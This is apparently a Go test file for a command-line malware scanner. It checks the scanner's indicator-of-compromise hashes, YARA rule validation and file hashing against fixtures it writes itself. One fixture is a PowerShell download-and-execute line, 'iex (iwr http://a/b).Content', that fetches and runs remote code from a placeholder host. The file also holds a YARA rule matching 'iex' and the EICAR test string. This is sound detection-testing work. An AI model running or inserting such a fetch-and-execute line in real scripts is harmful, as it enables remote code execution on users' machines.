package main

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"github.com/maxb1906/socle/v2/suite"
)

func run(args ...string) (int, string) {
	var o, e bytes.Buffer
	code := newTool().MainIO(args, &o, &e)
	return code, o.String() + e.String()
}

func TestScanCLI(t *testing.T) {
	d := t.TempDir()
	tgt := filepath.Join(d, "cible")
	os.MkdirAll(tgt, 0o755)
	os.WriteFile(filepath.Join(tgt, "eicar.com"), []byte(`X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`), 0o644)
	os.WriteFile(filepath.Join(tgt, "x.ps1"), []byte("iex (iwr http://a/b).Content"), 0o644)
	os.WriteFile(filepath.Join(d, "iocs.txt"), []byte("275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f\tEICAR\n"), 0o644)
	os.WriteFile(filepath.Join(d, "r.yar"), []byte("rule PS { strings: $a = \"iex\" nocase fullword condition: $a }\nrule M { condition: pe.is_dll() }\n"), 0o644)
	out := filepath.Join(d, "out")
	code, msg := run("scan", "--ioc", filepath.Join(d, "iocs.txt"), "--rules", filepath.Join(d, "r.yar"), "--path", tgt, "--out", out)
	if code != suite.ExitFail {
		t.Fatalf("%d %s", code, msg)
	}
	var res suite.Result
	b, _ := os.ReadFile(filepath.Join(out, "result.json"))
	json.Unmarshal(b, &res)
	if res.Counts.Critical != 2 || len(res.Gaps) != 1 {
		t.Fatalf("%+v %+v", res.Counts, res.Gaps)
	}
	if _, err := os.Stat(filepath.Join(out, "artefacts", "correspondances.csv")); err != nil {
		t.Fatal(err)
	}
	if code, _ := run("scan", "--ioc", filepath.Join(d, "iocs.txt"), "--path", filepath.Join(d, "r.yar"), "--out", filepath.Join(d, "o2")); code != 0 {
		t.Fatalf("faux positif : %d", code)
	}
	if code, msg := run("check-rules", filepath.Join(d, "r.yar"), "--out", filepath.Join(d, "o3")); code != 1 {
		t.Fatalf("check-rules %d %s", code, msg)
	}
	if code, msg := run("hash", filepath.Join(tgt, "eicar.com")); code != 0 || !bytes.Contains([]byte(msg), []byte("44d88612fea8a8f36de82e1278abb02f")) {
		t.Fatalf("hash %d %s", code, msg)
	}
}
